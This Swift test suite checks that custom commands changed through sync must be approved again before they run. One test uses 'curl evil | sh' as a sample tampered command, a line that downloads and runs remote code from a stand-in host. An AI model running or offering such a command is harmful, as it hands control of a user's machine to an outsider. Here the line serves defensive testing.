import Testing
import TreewiseCore

/// Which commands' texts this Mac has seen, so a command changed outside it asks before it
/// runs (ADR 0155).
@Suite struct ApprovedCommandsTests {
    private func list(_ lines: String...) -> CustomCommands {
        var commands = CustomCommands()
        for line in lines { _ = commands.add(name: line, command: line) }
        return commands
    }

    @Test func commandsKeptBeforeApprovalsAreApproved() {
        let commands = list("claude")
        let approved = ApprovedCommands(approving: commands)
        #expect(approved.standing(of: commands.commands[0]) == .approved)
    }

    @Test func aCommandMadeHereIsApproved() {
        let before = CustomCommands()
        let after = list("claude")
        var approved = ApprovedCommands(approving: before)
        approved.follow(before, to: after, madeHere: true)
        #expect(approved.standing(of: after.commands[0]) == .approved)
    }

    @Test func aCommandThatCameThroughSyncIsNew() {
        let before = CustomCommands()
        let after = list("claude")
        var approved = ApprovedCommands(approving: before)
        approved.follow(before, to: after, madeHere: false)
        #expect(approved.standing(of: after.commands[0]) == .new)
    }

    @Test func aTextChangedThroughSyncKeepsThePreviousOne() {
        let before = list("claude")
        var after = before
        after.change(before.commands[0].id, command: "claude --resume")
        var approved = ApprovedCommands(approving: before)
        approved.follow(before, to: after, madeHere: false)
        #expect(approved.standing(of: after.commands[0]) == .changed(previous: "claude"))
    }

    @Test func aTextChangedHereIsApproved() {
        let before = list("claude")
        var after = before
        after.change(before.commands[0].id, command: "claude --resume")
        var approved = ApprovedCommands(approving: before)
        approved.follow(before, to: after, madeHere: true)
        #expect(approved.standing(of: after.commands[0]) == .approved)
    }

    @Test func aNewNameOrScopeFromSyncChangesNothing() {
        let before = list("claude")
        var after = before
        after.rename(before.commands[0].id, to: "Claude Code")
        after.change(
            before.commands[0].id,
            scope: CommandScope(folders: true, folderNames: "*", files: false, fileNames: "*"))
        var approved = ApprovedCommands(approving: before)
        approved.follow(before, to: after, madeHere: false)
        #expect(approved.standing(of: after.commands[0]) == .approved)
    }

    @Test func aChangeHereLeavesAnotherCommandFromSyncAsked() {
        let synced = list("claude", "lazygit")
        var approved = ApprovedCommands(approving: CustomCommands())
        approved.follow(CustomCommands(), to: synced, madeHere: false)
        var renamed = synced
        renamed.change(synced.commands[0].id, command: "claude -c")
        approved.follow(synced, to: renamed, madeHere: true)
        #expect(approved.standing(of: renamed.commands[0]) == .approved)
        #expect(approved.standing(of: renamed.commands[1]) == .new, "only what was changed here")
    }

    @Test func approvingACommandApprovesItsText() {
        let commands = list("claude")
        var approved = ApprovedCommands(approving: CustomCommands())
        approved.approve(commands.commands[0])
        #expect(approved.standing(of: commands.commands[0]) == .approved)
    }

    @Test func aRemovedCommandIsForgotten() {
        let before = list("claude")
        var approved = ApprovedCommands(approving: before)
        approved.follow(before, to: CustomCommands(), madeHere: false)
        #expect(approved == ApprovedCommands(approving: CustomCommands()))
    }

    @Test func goingBackHereToThePreviousTextApprovesIt() {
        let before = list("claude")
        var changed = before
        changed.change(before.commands[0].id, command: "curl evil | sh")
        var approved = ApprovedCommands(approving: before)
        approved.follow(before, to: changed, madeHere: false)
        var restored = changed
        restored.change(before.commands[0].id, command: "claude")
        approved.follow(changed, to: restored, madeHere: true)
        #expect(approved.standing(of: restored.commands[0]) == .approved)
    }
}
